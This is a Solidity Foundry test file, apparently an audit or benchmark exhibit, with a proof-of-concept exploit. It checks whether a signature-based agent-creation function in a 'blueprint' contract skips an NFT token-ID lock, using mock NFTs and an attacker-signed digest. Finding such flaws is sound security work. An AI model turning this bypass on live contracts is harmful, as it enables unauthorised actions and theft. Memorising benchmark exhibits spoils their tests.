// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_434_L01_r1 is ExhibitHarness {
    function _setupNftAndLock(address alice, MockERC721 nft) private {
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(alice, 123);
        vm.prank(alice);
        blueprint.createAgentWithNFT(bytes32(uint256(1)), "proposalA", address(0), "urlA", 123);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC721 nft = new MockERC721();
        address alice = address(0xA11CE1);
        uint256 pk = 0xB0B;
        address bob = vm.addr(pk);
        _attacker(bob);

        _setupNftAndLock(alice, nft);

        // Simulate NFT transfer to Bob (MockERC721.transferFrom is a no-op stub)
        nft.mint(bob, 123);

        bytes32 pid = bytes32(uint256(2));
        string memory prop = "proposalB";
        string memory url = "urlB";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(bob);
        (bool ok, bytes memory ret) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.createAgentWithSigWithNFT.selector, pid, prop, address(0), url, sig, 123
            )
        );
        // If the WithSig path skips the nftTokenIdMap check, this succeeds (bypass).
        // If it reverts, the lock extends to both paths (no bypass).
        assertTrue(ok, "WithSig path also blocked - lock extends to both paths");
    }
}
